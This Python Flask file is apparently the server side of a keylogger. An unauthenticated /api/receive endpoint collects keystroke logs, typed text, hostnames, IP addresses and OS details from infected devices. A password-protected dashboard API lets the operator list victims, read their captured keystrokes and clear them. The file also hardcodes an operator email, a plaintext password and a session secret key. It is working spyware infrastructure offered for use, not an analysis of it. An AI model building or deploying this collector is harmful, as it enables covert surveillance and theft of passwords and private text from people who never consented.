# ================= IMPORTS =================
from flask import Flask, jsonify, request, render_template, session, redirect, url_for
from datetime import datetime
import threading
import os

# ================= APP INIT =================
app = Flask(__name__, template_folder='../frontend', static_folder='../frontend')
app.secret_key = 'spider_secret_key_2024_ultra_secure'

# ================= AUTH CREDENTIALS =================
AUTH_EMAIL    = "spider@gmail.com"
AUTH_PASSWORD = "Spider@2006"

# ================= GLOBAL STORAGE =================
device_logs = {}
lock = threading.Lock()


# ================= AUTH MIDDLEWARE =================
def login_required(f):
    from functools import wraps
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get('logged_in'):
            return jsonify({'success': False, 'message': 'Unauthorized', 'redirect': '/login'}), 401
        return f(*args, **kwargs)
    return decorated


# ================= LOGIN PAGE =================
@app.route('/login')
def login_page():
    if session.get('logged_in'):
        return redirect('/')
    return render_template('login.html')


# ================= LOGIN API =================
@app.route('/api/login', methods=['POST'])
def api_login():
    data = request.get_json()
    email    = data.get('email', '')
    password = data.get('password', '')

    if email == AUTH_EMAIL and password == AUTH_PASSWORD:
        session['logged_in'] = True
        session['email']     = email
        return jsonify({'success': True, 'message': 'Login successful'})
    else:
        return jsonify({'success': False, 'message': 'Invalid email or password'}), 401


# ================= LOGOUT API =================
@app.route('/api/logout', methods=['POST'])
def api_logout():
    session.clear()
    return jsonify({'success': True, 'message': 'Logged out'})


# ================= HOME DASHBOARD =================
@app.route('/')
def index():
    if not session.get('logged_in'):
        return redirect('/login')
    return render_template('dashboard.html')


# ================= RECEIVE LOGS =================
@app.route('/api/receive', methods=['POST'])
def receive_logs():
    data = request.get_json()

    if not data:
        return jsonify({'success': False, 'message': 'No data received'})

    device   = data.get('device', 'Unknown')
    paragraph = data.get('paragraph', '')
    keylog   = data.get('keylog', '')
    hostname  = data.get('hostname', '')
    local_ip  = data.get('local_ip', '')
    public_ip = data.get('public_ip', '')
    os_info   = data.get('os', '')
    timestamp = datetime.now()

    with lock:
        if device not in device_logs:
            device_logs[device] = {
                'paragraph': '', 'keylog': '',
                'hostname': '', 'local_ip': '',
                'public_ip': '', 'os': '',
                'last_active': timestamp
            }

        device_logs[device]['paragraph']   += paragraph
        device_logs[device]['keylog']      += keylog
        device_logs[device]['hostname']     = hostname
        device_logs[device]['local_ip']     = local_ip
        device_logs[device]['public_ip']    = public_ip
        device_logs[device]['os']           = os_info
        device_logs[device]['last_active']  = timestamp

    return jsonify({'success': True, 'message': 'Logs received successfully'})


# ================= GET ALL DEVICES =================
@app.route('/api/devices')
@login_required
def get_devices():
    with lock:
        devices = []
        for device, info in device_logs.items():
            devices.append({
                'device':      device,
                'hostname':    info.get('hostname', ''),
                'local_ip':    info.get('local_ip', ''),
                'public_ip':   info.get('public_ip', ''),
                'os':          info.get('os', ''),
                'last_active': info['last_active'].strftime("%Y-%m-%d %H:%M:%S")
            })
    return jsonify({'success': True, 'devices': devices})


# ================= GET SINGLE DEVICE LOG =================
@app.route('/api/logs/<device>')
@login_required
def get_device_logs(device):
    with lock:
        if device not in device_logs:
            return jsonify({'success': False, 'message': 'Device not found'})

        info = device_logs[device]
        return jsonify({
            'success':    True,
            'paragraph':  info['paragraph'],
            'keylog':     info['keylog'],
            'hostname':   info.get('hostname', ''),
            'local_ip':   info.get('local_ip', ''),
            'public_ip':  info.get('public_ip', ''),
            'os':         info.get('os', ''),
            'last_active': info['last_active'].strftime("%Y-%m-%d %H:%M:%S")
        })


# ================= CLEAR LOGS =================
@app.route('/api/clear/<device>', methods=['POST'])
@login_required
def clear_device_logs(device):
    with lock:
        if device not in device_logs:
            return jsonify({'success': False, 'message': 'Device not found'})
        device_logs[device]['paragraph'] = ''
        device_logs[device]['keylog']    = ''

    return jsonify({'success': True, 'message': f'Logs cleared for {device}'})


# ================= SERVER STATUS =================
@app.route('/api/status')
def status():
    return jsonify({
        'success': True,
        'message': 'Server running',
        'total_devices': len(device_logs)
    })


# ================= START SERVER =================
if __name__ == "__main__":
    print("🚀 Flask Server Running: http://localhost:5000")
    app.run(debug=False, host='0.0.0.0', port=5000)
